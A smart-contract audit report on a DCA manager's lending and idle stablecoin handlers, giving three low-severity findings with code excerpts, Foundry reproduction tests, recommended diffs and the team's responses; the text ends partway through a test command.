# [L-01] An empty schedule cannot restart at a smaller purchase size using earned interest

## Severity

Low

## Location

`DcaManager.sol#L182-L194`, `DcaManager.sol#L282-L307`, `DcaManager.sol#L644-L656`

## Summary

In `DcaManager`, an empty (`tokenBalance == 0`) or underfunded lending schedule cannot be restarted in place using accrued interest at a smaller valid purchase size whenever `minPurchaseAmount <= accruedInterest < oldPurchaseAmount`. Lowering the purchase size first reverts because `updatePurchaseAmount()` requires the new size not to exceed `tokenBalance`, while crediting interest first via `topUpFromInterest()` reverts because it checks whether the top up funds another purchase at the old, larger `purchaseAmount`. In production, users who finish a lending schedule cannot compound their non dust yield directly into a smaller DCA schedule and are forced to withdraw interest, pay extra gas and lending mint rounding costs to re deposit, or cannot restart at all if deposits on that route are paused.

## Description

`DcaManager` enforces two independent validation checks that deadlock when combined after a schedule's principal is spent down:

1. Purchase size edits check against current `tokenBalance` in `DcaManager.updatePurchaseAmount()` -> `_validatePurchaseAmount()`:

```solidity
function _validatePurchaseAmount(address token, uint256 purchaseAmount, uint256 tokenBalance) private view {
    uint256 minPurchaseAmount = s_tokenMinPurchaseAmounts[token];
    ...
    if (purchaseAmount < minPurchaseAmount) {
        revert DcaManager__PurchaseAmountMustBeAtLeastMinimum(token, minPurchaseAmount);
    }
    if (purchaseAmount > tokenBalance) {
        revert DcaManager__PurchaseAmountExceedsBalance(token, purchaseAmount, tokenBalance);
    }
}
```

Because `minPurchaseAmount > 0`, any call to `updatePurchaseAmount()` when `tokenBalance == 0` unconditionally reverts with `DcaManager__PurchaseAmountExceedsBalance`.

2. Interest top-ups check against the existing `purchaseAmount` in `DcaManager.topUpFromInterest()`:

```solidity
uint256 tokenBalance = dcaSchedule.tokenBalance;
uint256 purchaseAmount = dcaSchedule.purchaseAmount;
uint128 newTokenBalance = (tokenBalance + amount).toUint128();
// The credit must buy at least one more purchase than the balance could already fund, so
// interest cannot be moved over in dust. `purchaseAmount` is never zero: every write meets the
// token minimum.
if (newTokenBalance / purchaseAmount == tokenBalance / purchaseAmount) {
    revert DcaManager__TopUpDoesNotFundAnotherPurchase(token, scheduleId, amount);
}
```

When the schedule is empty and the interest top up is smaller than the stored `purchaseAmount`, both divisions evaluate to zero because Solidity truncates integer division. The equal purchase counts trigger `DcaManager__TopUpDoesNotFundAnotherPurchase` before the balance is credited, even if the interest could fund a purchase at a smaller valid size.

## Step-by-step scenario

Assume `USDT0` (6 decimals) on a LayerBank route (`1e27` `RAY` scale) with `minPurchaseAmount = 25 USDT0` (`25_000_000`):

1. Setup: At liquidity index `1.10 RAY`, a user creates their only schedule on the route with `depositAmount = 330 USDT0` and `purchaseAmount = 330 USDT0`. LayerBank mints `300_000_000` scaled shares.
2. Final purchase: At index `1.20 RAY`, a batch executes the `330 USDT0` purchase, burning `275_000_000` shares. `dcaSchedule.tokenBalance` drops to `0` while `dcaSchedule.purchaseAmount` remains `330 USDT0`. The user's remaining `25_000_000` shares are worth `30 USDT0`, and since `_lockedPrincipal == 0`, `getAccruedInterest` returns `30 USDT0`.
3. Attempt 1 (Lower purchase size first): User calls `updatePurchaseAmount(USDT0, scheduleId, 30_000_000)`. Even though `30 USDT0 >= 25 USDT0` (minimum), `_validatePurchaseAmount` checks `30_000_000 > 0` and reverts with `DcaManager__PurchaseAmountExceedsBalance`.
4. Attempt 2 (Top up interest first): User calls `topUpFromInterest(USDT0, scheduleId, 30_000_000)`. Because `purchaseAmount` is still `330 USDT0`, `newTokenBalance / 330_000_000` (`0`) equals `tokenBalance / 330_000_000` (`0`), reverting with `DcaManager__TopUpDoesNotFundAnotherPurchase`.

(More generally, this deadlock occurs in both directions whenever `tokenBalance < minPurchaseAmount <= tokenBalance + accruedInterest < oldPurchaseAmount`.)

## Why This Is Unlikely to Be Design Intent

- The comment states an anti dust check, not a `amount >= oldPurchaseAmount` requirement: `topUpFromInterest()` explicitly documents its check as preventing users from moving dust (`"so interest cannot be moved over in dust"`). It does not actually require `amount >= purchaseAmount` in general. for example, if `tokenBalance = 329 USDT0` and `purchaseAmount = 330 USDT0`, a `1 USDT0` top up succeeds (`330 / 330 == 1 > 0`). Here, `30 USDT0` exceeds the `25 USDT0` token minimum and is enough to run a valid non dust schedule.
- Inconsistency with `depositToken()` and post purchase state: `DcaManager` already allows `tokenBalance < purchaseAmount` both naturally after final purchases/withdrawals and inside `depositToken()`, which performs no `purchaseAmount` check and accepts a `30 USDT0` (or even `1 wei`) deposit when `purchaseAmount == 330 USDT0`.
- The exact end state is already permitted via an indirect workaround: When deposits are unpaused, the user can call `withdrawAllAccumulatedInterest()` (`30 USDT0`), then `depositToken(USDT0, scheduleId, 30_000_000)`, and then `updatePurchaseAmount(USDT0, scheduleId, 30_000_000)`, reaching the exact state (`tokenBalance = 30, purchaseAmount = 30`) that the in place `topUpFromInterest` path blocks.

## Impact

- No loss or permanent freeze of funds: Users can still withdraw their `30 USDT0` of interest to their wallet via `withdrawAllAccumulatedInterest()` and delete the empty schedule via `deleteDcaSchedule()`.
- Functional DoS on in place compounding & extra costs: Users with `minPurchaseAmount <= accruedInterest < oldPurchaseAmount` cannot use the cashless `topUpFromInterest()` path to restart an empty/near empty schedule. When route deposits are active, they must execute multiple transactions (`withdrawAllAccumulatedInterest` -> `depositToken` -> `updatePurchaseAmount`, or recreate the schedule), paying extra gas and exposing the re deposit to an additional round of LayerBank mint/redeem rounding.

## Recommendation

Allow an interest top up when it raises the balance from below the token minimum to at least that minimum, provided the minimum is smaller than the stored purchase size.

```diff
         uint256 tokenBalance = dcaSchedule.tokenBalance;
         uint256 purchaseAmount = dcaSchedule.purchaseAmount;
         uint128 newTokenBalance = (tokenBalance + amount).toUint128();
-        // The credit must buy at least one more purchase than the balance could already fund, so
-        // interest cannot be moved over in dust. `purchaseAmount` is never zero: every write meets the
-        // token minimum.
-        if (newTokenBalance / purchaseAmount == tokenBalance / purchaseAmount) {
+        uint256 minPurchaseAmount = s_tokenMinPurchaseAmounts[token];
+        // Crossing the minimum lets the caller lower the purchase size after crediting interest.
+        bool enablesSmallerPurchase = tokenBalance < minPurchaseAmount
+            && minPurchaseAmount < purchaseAmount && newTokenBalance >= minPurchaseAmount;
+        if (newTokenBalance / purchaseAmount == tokenBalance / purchaseAmount && !enablesSmallerPurchase) {
             revert DcaManager__TopUpDoesNotFundAnotherPurchase(token, scheduleId, amount);
         }
```

## Team Response

Fixed.

This is valid. No funds are at risk, and a workaround exists (withdraw the interest, deposit it, then lower the purchase amount), but that workaround pays the lending round trip that `topUpFromInterest` exists to avoid.

We will not adopt the proposed fix. It adds a special case to `topUpFromInterest` that covers exactly the deadlock band. The deadlock comes from `updatePurchaseAmount`: it refuses a new amount above the current `tokenBalance`. That bound protects nothing. A schedule with `purchaseAmount > tokenBalance` already arises from normal spend-down and from partial withdrawals, and purchases already refuse such a row (`DcaManager__ScheduleBalanceNotEnoughForPurchase`).

Fixed in `d46f208b`, merged to `main` in `c19d9a8f` (PR #198). `updatePurchaseAmount` keeps the token-minimum check and no longer bounds the amount by `tokenBalance`. `createDcaSchedule` keeps both checks. In the reported scenario, the user lowers the purchase amount to 30 USDT0 first, then tops up 30 USDT0 of interest; the existing top-up rule accepts that (30 / 30 = 1 > 0 / 30). `updatePurchaseAmount` stays blocked during a protected purchase window, so the change gives no new way to invalidate a refreshed batch. New tests cover the scenario: `TopUpFromInterestTest.testEmptyScheduleRestartsSmallerFromInterest` and `…WhileDepositsArePaused`. In each, the top-up is refused at the old size, accepted after lowering, and the row then buys. They pass on the mocks and on a LayerBank mainnet fork.

PR #204 (`ac5782c8`) later renamed `updatePurchaseAmount` to `setPurchaseAmount`, and its event to `DcaManager__PurchaseAmountSet`, with no change in behaviour.

# [L-02] Residual scaled share after withdrawLendingShares is reclassified as accrued interest (getAccruedInterest > 0), causing withdrawAllAccumulatedInterest to revert across healthy routes

## Severity

Low

## Location

`DcaManager.sol#L310-L325`, `DcaManager.sol#L332-L350`, `LendingHandler.sol#L68-L82`, `LayerBankHandler.sol#L101-L110`

## Description

`DcaManager.withdrawLendingShares(token, routeIndex)` is the in-kind recovery exit used when redeeming lending shares for underlying stablecoins fails (e.g., an illiquid LayerBank reserve with insufficient cash, or a `USDT0` sender block on `lRooUSDT0`). It zeroes `dcaSchedule.tokenBalance` on every schedule the caller holds on `(token, routeIndex)` and calls `ILendingHandler.withdrawShares(msg.sender)`.

As documented in `LayerBankHandler._protocolTransferShares` (`src/layerbank/LayerBankHandler.sol:101-110`) and `docs/relaunch/R119-in-kind-lending-exit.md`, because LayerBank `aToken.transfer` takes an underlying amount rather than scaled shares, `_protocolTransferShares` sends the floored underlying amount `_sharesToStablecoin(sharesAmount, _viewExchangeRate())` so that an upstream Aave round-up `rayDiv` can never burn more than `sharesAmount`. Under live LayerBank's half-up `rayDiv` (`(amount * 1e27 + index / 2) / index`), whenever `1e27 index / 2`, this floored transfer moves `bookedShares - 1` scaled shares and intentionally leaves `1` residual scaled share in `s_shares[user]`.

However, an unintended cross-contract side effect occurs between that `1` residual share and `DcaManager`'s interest accounting:

1. Because `DcaManager.withdrawLendingShares` zeroed `dcaSchedule.tokenBalance` across all of the user's schedules on `(token, routeIndex)`, `_lockedPrincipal(user, token, routeIndex)` is now `0`.
2. At any `index >= 1e27`, `_sharesToStablecoin(1, index) = floor(index / 1e27) >= 1` (`1` base unit while `index = 1 > 0 == stablecoinLockedInDcaSchedules`).
3. When the user subsequently calls `DcaManager.withdrawAllAccumulatedInterest(tokens, routeIndexes)` across their lending routes - even if a frontend filters `(tokens, routeIndexes)` to pairs where `getAccruedInterest(user, token, routeIndex) > 0` - the exited `(token, routeIndex)` pair is not skipped. Instead, `LendingHandler.withdrawInterest` calls `_redeemShares` -> `i_pool.withdraw(...)` on the still-illiquid (or `USDT0`-blocked) LayerBank reserve, reverting the entire multi-route transaction and rolling back interest withdrawals from all healthy routes in the call.

## Affected code

```solidity
// src/DcaManager.sol:310-325
    function withdrawAllAccumulatedInterest(address[] calldata tokens, uint256[] calldata routeIndexes)
        external
        override
        whenUserMutationsAllowed
        nonReentrant
    {
        uint256 pairCount = _requirePairedWithdrawalArrays(tokens, routeIndexes);
        for (uint256 i; i < pairCount; ++i) {
            address handler = i_operationsAdmin.getHandler(tokens[i], routeIndexes[i]);
            if (handler == address(0)) continue;
            // Skip idle routes so a mixed idle+lending call still withdraws interest
            // from the indexes that yield. Unassigned pairs already continued above.
            if (!_isLendingRoute(routeIndexes[i])) continue;
            _withdrawInterest(ILendingHandler(handler), tokens[i], routeIndexes[i]);
        }
    }

// src/DcaManager.sol:332-350
    function withdrawLendingShares(address token, uint256 routeIndex)
        external
        override
        whenUserMutationsAllowed
        nonReentrant
    {
        _checkTokenIsLent(token, routeIndex);
        ILendingHandler lendingHandler = ILendingHandler(address(_handler(token, routeIndex)));
        uint64[] memory scheduleIds = s_scheduleIds[msg.sender][token];
        uint256 scheduleCount = scheduleIds.length;
        for (uint256 i; i < scheduleCount; ++i) {
            uint64 scheduleId = scheduleIds[i];
            DcaSchedule storage dcaSchedule = _callersSchedule(token, scheduleId);
            if (dcaSchedule.routeIndex != routeIndex || dcaSchedule.tokenBalance == 0) continue;
            dcaSchedule.tokenBalance = 0;
            emit DcaManager__TokenBalanceUpdated(token, scheduleId, 0);
        }
        lendingHandler.withdrawShares(msg.sender);
    }

// src/LendingHandler.sol:49-60
    function withdrawInterest(address user, uint256 stablecoinLockedInDcaSchedules) external override onlyDcaManager {
        uint256 exchangeRate = _exchangeRate();
        uint256 userShares = s_shares[user];
        uint256 totalStablecoinInLending = _sharesToStablecoin(userShares, exchangeRate);
        if (totalStablecoinInLending <= stablecoinLockedInDcaSchedules) {
            return; // No interest to withdraw
        }
        uint256 stablecoinInterestAmount;
        unchecked {
            stablecoinInterestAmount = totalStablecoinInLending - stablecoinLockedInDcaSchedules;
        }
        uint256 stablecoinReceived = _redeemShares(user, userShares, stablecoinInterestAmount, exchangeRate);

// src/layerbank/LayerBankHandler.sol:101-110
    /**
     * @dev aToken transfers take an underlying amount, so send the floored underlying of
     *      `sharesAmount`; the aToken moves its rounded `rayDiv` at the live index. With
     *      `index >= RAY` that is `sharesAmount` under upstream Aave's round-up and `sharesAmount` or
     *      one less under live LayerBank's half-up, never more. The shared base debits what moved; at
     *      most one share stays booked to the user.
     */
    function _protocolTransferShares(address to, uint256 sharesAmount) internal override {
        IERC20(address(i_aToken)).safeTransfer(to, _sharesToStablecoin(sharesAmount, _viewExchangeRate()));
    }
```

## Impact

Workflow and availability friction on multi-route interest claims after an in-kind exit; no funds are at risk:

1. After a user exits an impaired LayerBank route via `withdrawLendingShares`, the combination of `s_shares[user] == 1` and `tokenBalance == 0` causes `getAccruedInterest(user, token, routeIndex)` to report positive accrued interest (`1` base unit while `index < 2e27`) on the exited route.
2. Any `withdrawAllAccumulatedInterest` call that includes the exited `(token, routeIndex)` pair (including frontend calls that include all pairs where `getAccruedInterest > 0`) attempts a cash redemption (`i_pool.withdraw`) of that `1` share on the impaired reserve and reverts the entire batch, blocking interest collection from healthy routes unless the user either calls `withdrawLendingShares` a second time to sweep the `1` share or manually omits the exited pair.

## Proof of concept

Save the following test as `test/unit/ResidualShareWithdrawAllInterestTest.t.sol` and run:

```solidity
STABLECOIN_TYPE=DOC LENDING_PROTOCOL=layerbank SWAP_TYPE=mocSwaps forge test --match-contract ResidualShareWithdrawAllInterestTest -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {BaseDeploymentTest} from "./deployment/BaseDeploymentTest.t.sol";
import {DeployLayerBankHandler} from "../../script/DeployLayerBankHandler.s.sol";
import {LayerBankDocHandlerMoc} from "../../src/layerbank/LayerBankDocHandlerMoc.sol";
import {MockLayerBankAToken} from "../mocks/MockLayerBank.sol";
import {MockStablecoin} from "../mocks/MockStablecoin.sol";
import "../Constants.sol";
import {scheduleAt} from "test/utils/ScheduleAt.sol";

contract ResidualShareWithdrawAllInterestTest is BaseDeploymentTest {
    uint256 internal constant ROUTE_LENDING = 31;
    uint256 internal constant DEPOSIT = 400 ether;

    address internal constant USER = address(0x7777);

    MockStablecoin internal tokenImpaired;
    MockStablecoin internal tokenHealthy;

    LayerBankDocHandlerMoc internal handlerImpaired;
    LayerBankDocHandlerMoc internal handlerHealthy;

    MockLayerBankAToken internal aTokenImpaired;
    MockLayerBankAToken internal aTokenHealthy;

    function setUp() public override {
        string memory coinType = vm.envOr("STABLECOIN_TYPE", DOC_STRING);
        if (keccak256(abi.encodePacked(coinType)) != keccak256(abi.encodePacked(DOC_STRING))) {
            vm.skip(true);
            return;
        }
        if (block.chainid != ANVIL_CHAIN_ID) {
            vm.skip(true);
            return;
        }
        super.setUp();

        tokenImpaired = MockStablecoin(helperConfig.getStablecoin());
        tokenHealthy = new MockStablecoin(OWNER);
        address mocProxy = helperConfig.getActiveNetworkConfig().mocProxy;

        DeployLayerBankHandler deployer = new DeployLayerBankHandler();
        handlerImpaired = LayerBankDocHandlerMoc(
            payable(deployer.deployMocksAndHandler(
                    address(dcaManager), address(tokenImpaired), mocProxy, makeAddr(FEE_COLLECTOR_STRING), OWNER
                ))
        );
        handlerHealthy = LayerBankDocHandlerMoc(
            payable(deployer.deployMocksAndHandler(
                    address(dcaManager), address(tokenHealthy), mocProxy, makeAddr(FEE_COLLECTOR_STRING), OWNER
                ))
        );

        aTokenImpaired = MockLayerBankAToken(address(handlerImpaired.i_aToken()));
        aTokenHealthy = MockLayerBankAToken(address(handlerHealthy.i_aToken()));

        vm.startPrank(OWNER);
        operationsAdmin.registerRoute(ROUTE_LENDING, true);
        dcaManager.setTokenMinPurchaseAmount(address(tokenHealthy), MIN_PURCHASE_AMOUNT);
        operationsAdmin.assignHandler(address(tokenImpaired), ROUTE_LENDING, address(handlerImpaired));
        operationsAdmin.assignHandler(address(tokenHealthy), ROUTE_LENDING, address(handlerHealthy));
        vm.stopPrank();

        // Advance 30 days before user entry so the market index is > 1e27 (as on live Rootstock).
        vm.warp(block.timestamp + 30 days);

        tokenImpaired.mint(USER, DEPOSIT);
        tokenHealthy.mint(USER, DEPOSIT);
        vm.startPrank(USER);
        tokenImpaired.approve(address(handlerImpaired), type(uint256).max);
        tokenHealthy.approve(address(handlerHealthy), type(uint256).max);
        dcaManager.createDcaSchedule(
            address(tokenImpaired), DEPOSIT, MIN_PURCHASE_AMOUNT, MIN_PURCHASE_PERIOD, ROUTE_LENDING
        );
        dcaManager.createDcaSchedule(
            address(tokenHealthy), DEPOSIT, MIN_PURCHASE_AMOUNT, MIN_PURCHASE_PERIOD, ROUTE_LENDING
        );
        vm.stopPrank();
    }

    function test_residualShareAfterInKindExit_rollsBackMultiRouteWithdrawAllInterest() external {
        uint256 sharesBefore = handlerImpaired.getUserShares(USER);
        uint256 baseTs = block.timestamp + 90 days;
        uint256 chosenTs;
        for (uint256 offset = 0; offset < 1 days; offset += 1 hours) {
            vm.warp(baseTs + offset);
            uint256 idx = aTokenImpaired.getNormalizedIncome();
            if ((sharesBefore * idx) % 1e27 > idx / 2) {
                chosenTs = baseTs + offset;
                break;
            }
        }
        assertGt(chosenTs, 0);

        uint256 healthyInterest = dcaManager.getAccruedInterest(USER, address(tokenHealthy), ROUTE_LENDING);
        assertGt(healthyInterest, 4 ether);

        // 1. Reserve 1 becomes illiquid (cash redemptions revert, receipt-token transfers remain open).
        aTokenImpaired.setRevertOnBurn(true);

        // 2. User exits the illiquid route in-kind via `withdrawLendingShares`.
        vm.prank(USER);
        dcaManager.withdrawLendingShares(address(tokenImpaired), ROUTE_LENDING);

        assertEq(scheduleAt(dcaManager, USER, address(tokenImpaired), 0).tokenBalance, 0);
        assertEq(handlerImpaired.getUserShares(USER), 1);
        assertEq(dcaManager.getAccruedInterest(USER, address(tokenImpaired), ROUTE_LENDING), 1);

        // 3. User calls `withdrawAllAccumulatedInterest` across both routes; the 1-share redeem on the
        //    illiquid route reverts and rolls back `tokenHealthy`'s interest payout.
        address[] memory tokens = new address[](2);
        tokens[0] = address(tokenHealthy);
        tokens[1] = address(tokenImpaired);
        uint256[] memory routeIndexes = new uint256[](2);
        routeIndexes[0] = ROUTE_LENDING;
        routeIndexes[1] = ROUTE_LENDING;

        uint256 userHealthyBalanceBefore = tokenHealthy.balanceOf(USER);

        vm.expectRevert(bytes("MockLayerBankAToken: insufficient liquidity"));
        vm.prank(USER);
        dcaManager.withdrawAllAccumulatedInterest(tokens, routeIndexes);

        assertEq(tokenHealthy.balanceOf(USER), userHealthyBalanceBefore);

        // 4. Control: sweeping the 1-share remainder with a second `withdrawLendingShares` zeroes `s_shares`,
        //    after which the same multi-route `withdrawAllAccumulatedInterest` call succeeds.
        vm.prank(USER);
        dcaManager.withdrawLendingShares(address(tokenImpaired), ROUTE_LENDING);
        assertEq(handlerImpaired.getUserShares(USER), 0);

        vm.prank(USER);
        dcaManager.withdrawAllAccumulatedInterest(tokens, routeIndexes);
        assertEq(tokenHealthy.balanceOf(USER) - userHealthyBalanceBefore, healthyInterest);
    }
}
```

## Recommendation

- **Option A (Sweep the 1-share half-up remainder inside `_protocolTransferShares` when needed):** Using `_underlyingForExactScaledBurn` (`floor + 1`) upfront was rightly avoided in `R119` because under upstream Aave's round-up `rayDiv` it would transfer `sharesAmount + 1` and revert `LendingHandler__ShareConsumptionMismatch`. Measuring `scaledBalanceOf(address(this))` around the floored transfer allows sweeping only the 1-share half-up rounding remainder in the same call while preserving both upstream round-up compatibility and `LendingHandler.withdrawShares`'s zero/excess consumption guards (under round-up, `sharesBefore - sharesAfter == sharesAmount` on the first transfer so the branch never runs; under half-up, `_rayDiv(underlying, index) < sharesAmount` only occurs when `1e27 < index < 2e27`, where transferring `_sharesToStablecoin(1, index) == 1` moves the remaining `1` share):

```diff
// src/layerbank/LayerBankHandler.sol:108-110
    function _protocolTransferShares(address to, uint256 sharesAmount) internal override {
-       IERC20(address(i_aToken)).safeTransfer(to, _sharesToStablecoin(sharesAmount, _viewExchangeRate()));
+       uint256 index = _viewExchangeRate();
+       uint256 underlying = _sharesToStablecoin(sharesAmount, index);
+       uint256 sharesBefore = _receiptSharesBalance();
+       IERC20(address(i_aToken)).safeTransfer(to, underlying);
+       uint256 sharesAfter = _receiptSharesBalance();
+       if (
+           _rayDiv(underlying, index) < sharesAmount && sharesAfter < sharesBefore
+               && sharesBefore - sharesAfter == sharesAmount - 1
+       ) {
+           IERC20(address(i_aToken)).safeTransfer(to, _sharesToStablecoin(1, index));
+       }
    }
```

- **Option B (Documentation / Caller guidance if single-transfer is kept for gas):** Document on `IDcaManager.withdrawLendingShares` and `withdrawAllAccumulatedInterest` that because `withdrawLendingShares` zeroes `tokenBalance` while `_protocolTransferShares` can leave `1` residual share in `s_shares[user]`, `getAccruedInterest(user, token, routeIndex)` will still return `> 0` after the first exit call, and callers must either exclude the impaired `(token, routeIndex)` from `withdrawAllAccumulatedInterest` or invoke `withdrawLendingShares` a second time to clear the residual share.

## Team Response

Fixed.

Valid as Low. We reproduced the reported case against the merged contracts. The first in-kind withdrawal can leave one scaled share while clearing the route's schedule balances. That remaining claim then appears as accrued interest. If its cash redemption fails, a bulk interest withdrawal that includes the pair reverts atomically, including healthy pairs.

Fixed in `01f82679` (PR #199). `withdrawShares` now books zero when exactly one share remains after the measured transfer. That share stays in the handler and backs no user balance. Under the current rounding it is worth at most one base unit of the stablecoin, less than the gas cost of a second transfer. A larger remainder stays booked to the user and can be recovered later. The bulk interest withdrawal then finds no accrued interest for the pair and skips it. The measured share debit and the zero/excess-consumption checks are kept; no rounding change or general per-pair `try/catch` is planned. `ResidualShareWithdrawAllInterestTest` reproduces the reported scenario: `withdrawAllAccumulatedInterest` reverts on the previous code and pays the healthy route with the fix. `LAYERBANK_ROUNDING.md` works one example through.

# [L-03] Idle USDT0 handler: after an issuer burn and unblock, later deposits pay earlier users' claims

## Severity

Low

## Location

`IdleHandler.sol#L11-L15`, `DcaManager.sol#L123-L163`, `DcaManager.sol#L171-L179`, `DcaManager.sol#L737-L761`, `TokenHandler.sol#L80-L85`

## Summary

An idle handler holds every user's principal as one stablecoin balance, and nothing compares that balance with the principal `DcaManager` books for the route. USDT0's issuer can burn the handler's balance. Once the handler is unblocked after the burn (or at once, for a burn through `oftContract`, which needs no block), every idle USDT0 schedule keeps its booked balance against an empty handler, deposits are accepted, and the next depositor's cash pays earlier users' withdrawals and the swapper's purchases for their schedules.

## Description

The idle handler is the pooled cover for every schedule on its route:

```solidity
// IdleHandler.sol:11-15
 * @dev Deposits stay on this contract as the stablecoin itself. There is no per-user handler ledger:
 *      schedule `tokenBalance` in DcaManager is the liability, and handler cash is the pooled cover.
 *      Withdrawals and batch funding take the amounts DcaManager supplies; an overstatement against
 *      another user's pooled cash is refused only by schedule ownership and the manager's balance
 *      checks, not by a shadow book here.
```

USDT0 on Rootstock (`0x779Ded0c9e1022225f8E0630b35a9b54bE713736`, implementation `TetherTokenOFTExtension`) gives its owner three powers over any holder, contracts included:

- `addToBlockedList` blocks an address (`WithBlockedList.sol:31-34`); a blocked sender reverts `TetherToken: from is blocked` (`TetherToken.sol:52`), and a blocked `msg.sender` of `transferFrom` reverts `Blocked: msg.sender is blocked` (`TetherToken.sol:59-65`, `WithBlockedList.sol:24-27`).
- `destroyBlockedFunds` burns a blocked address's whole balance (`TetherToken.sol:90-95`).
- `setOFTContract` names the address allowed to call `crosschainBurn(from, amount)`, which burns any amount from any unblocked holder, so the target never has to be blocked (`OFTExtension.sol:42-51`).

`test_T0_usdt0BlocklistFactsByBehaviour` and `test_T1c_oftContractBurn_noBlockNeeded` below check these on the live token.

**While the handler is blocked**, both principal exits, `withdrawToken` and `deleteDcaSchedule`, pay out through `_withdrawToken` (`TokenHandler.sol#L82`) and revert, and due batches revert with `STF`. New deposits also revert, because the handler is `msg.sender` of the deposit pull (`TokenHandler.sol#L71`). The LayerBank route keeps an exit under the same block: `withdrawLendingShares` hands over the receipt tokens instead of moving USDT0 out of the handler (`DcaManager.sol#L332-L350`, `AUDIT_GUIDE.md#L276-L278`). The idle route has no equivalent.

**After the burn and an unblock**, every schedule still carries its `tokenBalance`. `createDcaSchedule` and `depositToken` pull new cash into the same handler without comparing it with the booked total (`DcaManager.sol#L149`, `#L178`). A withdrawal checks only the caller's own schedule, then asks the handler to pay:

```solidity
// DcaManager.sol:741-760
        DcaSchedule storage dcaSchedule = _callersSchedule(token, scheduleId);
        uint128 tokenBalance = dcaSchedule.tokenBalance;
        if (withdrawalAmount == type(uint256).max) withdrawalAmount = tokenBalance;
        if (withdrawalAmount == 0) revert DcaManager__WithdrawalAmountMustBeGreaterThanZero();
        if (withdrawalAmount > tokenBalance) {
            revert DcaManager__WithdrawalAmountExceedsBalance(token, withdrawalAmount, tokenBalance);
        }
        ...
        routeIndex = dcaSchedule.routeIndex;
        dcaSchedule.tokenBalance = newTokenBalance;
        emit DcaManager__TokenBalanceUpdated(token, scheduleId, newTokenBalance);
        ...
        handler = _handler(token, routeIndex);
        handler.withdrawToken(msg.sender, withdrawalAmount);
```

The first earlier user to withdraw is paid from the new deposit. Purchases spend the same pooled cash (`DcaManager.sol#L541-L542`), so a routine batch for an earlier user's schedule is also paid with the later depositor's stablecoin.

This breaks `PROPERTIES.md` GL-04: "Each idle handler's stablecoin balance covers the total nominal principal of every live schedule on its route" (`PROPERTIES.md#L41`). The guide's bound on outflows (`AUDIT_GUIDE.md#L186-L187`) still holds, because every payout follows a debit of the caller's own schedule. What fails is the cash behind those debits, so after a burn a debit of one schedule pays out another user's cash.

Prior reviews closed the missing handler-side per-user book on idle routes because no path produced a ledger/cash mismatch; an issuer burn is such a path, shown below on the live token. On the idle route after a burn, a withdrawal pays out another user's cash. R87 removed the idle per-user ledger and accepted "the residual risk of an undiscovered DcaManager over-debit bug" (`docs/relaunch/R87-deferred-gas-candidates.md#L79-L81`). Its proof treats create, deposit, purchase, withdraw and delete as "the only five liability-changing transitions" and requires handler cash to be "at least the sum of all live idle liabilities" (`#L57-L66`, `#L86-L87`). An issuer burn lowers handler cash outside those five transitions. The removed ledger moved with the same amounts as `tokenBalance`, so it would not have caught a burn either.

The USDRIF and DOC idle handlers have the same book. Their token code lets the role holders burn any balance (`MocRC20.sol:88-90`, `DocToken.sol:650-652`), but the contracts holding those roles today burn only the redeeming account's own balance (live MoC v2 `main-sc-protocol-v2@3.0.9` (`MocRif`, `MocCARC20`): `MocCoreExpansion.sol:177` `tpTokens[i].burn(sender_, qTP)` burns the redeemer's balance and `MocBaseBucket.sol:472` burns MoC's own; MoC v1 `MoCExchange.sol:411`, `:512`). USDT0 is the token whose issuer can reach the handler today.

**Scope.** `AUDIT_GUIDE.md#L273-L275` assumes listed stablecoins "remain correct and available" and that "pauses can revert purchases or withdrawals". That line does not name the idle route's missing in-kind exit or the loss passing to later depositors. BitChill already designs for issuer action against its handlers: R83 added `restoreSwapRouterApproval` and `restoreLendingApproval` because "whether an allowance survives is the token issuer's decision, not BitChill's" (`docs/relaunch/R83-standing-spender-approvals.md#L198-L201`).

## Attack path

1. Alice, Bob and Carol each hold 900 USDT0 booked on the idle USDT0 route.
2. The USDT0 owner blocks the idle handler and calls `destroyBlockedFunds` on it. The three schedules still book 900 each against 0 USDT0.
3. The owner unblocks the handler. Deposits on the pair are open.
4. Dave deposits 1,000 USDT0. Bob withdraws 900 in full, paid from Dave's deposit. Dave is booked at 1,000 against 100 in the handler.

With a burn through `oftContract`, the owner replaces steps 2 and 3 with two calls, `setOFTContract` naming a burner and `crosschainBurn` from it, and the handler is never blocked (`test_T1c_oftContractBurn_noBlockNeeded`). At block 9,417,899 `oftContract` is `0x1a594d5d5d1c426281C1064B07f23F57B2716B61`, whose `token()` is USDT0, so this path starts with that reassignment.

## Impact

Measured on a Rootstock fork at block 9,417,899, with the production `DeployFinal.deployStack` launch config and the live USDT0, SwapRouter02, launch pools, MoC oracle and LayerBank Pool:

- While the handler is blocked, Alice's and Carol's `withdrawToken` and Bob's `deleteDcaSchedule` revert, no purchase runs, and a new deposit reverts. rBTC bought before the block stays claimable.
- `destroyBlockedFunds` removes 2,700 USDT0, all of the idle principal. The three schedules still book 900 each.
- After the unblock, Dave deposits 1,000 USDT0 and Bob withdraws his 900 in full from Dave's cash. Dave stays booked at 1,000 against 100 USDT0 in the handler. A burn through `oftContract` gives the same result with no block.
- On the repo's `DcaDappTest` fixture, a routine batch for an earlier user's schedule spends 200 of a later depositor's 1,000, leaving that depositor booked at 1,000 against 800.

The transfer to later depositors continues until the owner pauses deposits on the pair (`OperationsAdmin.sol#L120`). A partial burn can also go unnoticed for that time: a monitor that sums the latest `TokenBalanceUpdated` per schedule misses every schedule that has had no deposit, purchase or withdrawal since it was created, because `createDcaSchedule` emits no `TokenBalanceUpdated` (`DcaManager.sol#L123-L163`).

## Likelihood

Low. It needs the USDT0 issuer to burn the shared idle handler's balance. If the issuer acts against one flagged depositor's address instead, that address holds nothing to burn: its USDT0 sits in the shared handler, purchases for its schedule continue, and the rBTC leaves as native coin (`test_T4_blockingTheDepositorDoesNotStopConversion`). Any issuer action against those funds has to target the handler, and every idle USDT0 user is exposed to it.

## Proof of concept

Save `Usdt0ForkBase.sol` and `Usdt0IssuerBlockFork.t.sol` (both below) under `test/usdt0fork/`. They run only against a Rootstock mainnet fork; without `--fork-url`, `setUp` skips them. Run with forge 1.7.1, the version the repo's CI pins (`audit-reference/github/workflows/test.yml#L33`); the printed output, gas included, is from that version. forge 1.8.5 stops against `public-node.rsk.co` with `-32603 Internal server error` before any test runs.

```solidity
FOUNDRY_OPTIMIZER=false SWAP_TYPE=dexSwaps LENDING_PROTOCOL=layerbank EXPECTED_LENDING_PROTOCOL=layerbank STABLECOIN_TYPE=USDT0 \
  forge test --match-contract Usdt0IssuerBlockForkTest \
